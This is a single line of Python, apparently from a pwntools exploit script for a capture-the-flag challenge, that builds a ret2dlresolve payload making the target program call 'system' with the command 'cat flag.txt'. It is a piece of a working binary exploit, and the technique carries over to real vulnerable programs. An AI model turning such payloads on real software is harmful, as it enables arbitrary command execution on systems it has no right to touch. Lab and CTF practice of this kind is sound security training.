dl = Ret2dlresolvePayload(elf,
                          symbol="system",
                          args=["cat flag.txt"],
                          data_addr=0x404900)
